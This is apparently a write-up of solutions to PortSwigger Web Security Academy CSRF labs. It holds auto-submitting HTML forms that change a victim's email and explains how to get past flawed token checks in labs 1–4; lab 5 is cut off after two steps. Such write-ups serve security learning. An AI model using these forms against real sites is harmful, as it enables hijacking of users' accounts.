# CSRF
## Lab-1: CSRF vulnerability with no defenses
<img width="1282" height="346" alt="image" src="https://github.com/user-attachments/assets/17faa5d1-cd71-4fcd-a02f-13379fadcdce" /><br>
### Soln:
**-> Login with the given creds and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<html>
    <body>
        <form action="https://0a6100f00402965480798ff900440054.web-security-academy.net/my-account/change-email" method="POST">
            <input type="hidden" name="email" value="aa@gmail.com" />
        </form>
        <script>
            document.forms[0].submit();
        </script>

    </body>
</html>
```
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-2: CSRF where token validation depends on request method
<img width="1238" height="372" alt="Screenshot 2026-12-07 185848" src="https://github.com/user-attachments/assets/6a6fdbb7-7f4e-4ca1-8b06-11c5911199f3" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<form class="change-email-form" name="email" action="https://0ac700f6045ce12180a00390005f00be.web-security-academy.net/my-account/change-email" method="GET">
          <input required type="email" name="email" value="fdgf@gmail.com">
          <input required type="hidden" name="csrf" value="JOdPxUAYfve87nIdk3kadPMFuoccPHX0">
</form>

<script>
        document.forms[0].submit();
</script>
```
**-> As it attempts to block CSRF attacks, so there will be a token validation so to skip that we use GET request** <br>
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-3: CSRF where token validation depends on token being present
<img width="1212" height="395" alt="image" src="https://github.com/user-attachments/assets/41fdd43a-9940-42eb-833d-b1b7fb426a3a" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<form class="change-email-form" name="email" action="https://0a39008b04fb506d82e4f21500c100db.web-security-academy.net/my-account/change-email" method="POST">
      <input required type="email" name="email" value="cdads@gmail.com">
</form>

<script>
        document.forms[0].submit();
</script>
```
**-> As it depends on token being present so if it is there it checks and if it matches then it will allows u else if token is not present then it will allow u directly** <br>
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-4: CSRF where token is not tied to user session
<img width="1215" height="467" alt="image" src="https://github.com/user-attachments/assets/15afcc4a-3e45-4062-a447-ed496aeb3434" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
 <form class="login-form" name="change-email-form" action="https://0ac7009f0378511880cd1c9400a6004e.web-security-academy.net/my-account/change-email" method="POST">
          
        <input required type="email" name="email" value="afgbfd@gmail.com">
        <input required type="hidden" name="csrf" value="kJqNN2CF3S0cmnt4i8StuGEWMrLXkY5r">
</form>

<script>
         document.forms[0].submit();
</script>
```
**-> As the token is not tied to user session which mean that the application maintains a global pool of tokens that it has issued and accepts any token that appears in this pool.. so the attacker can log in and give his Token where the application will validate it** <br>
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-5: CSRF where token is tied to non-session cookie
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>



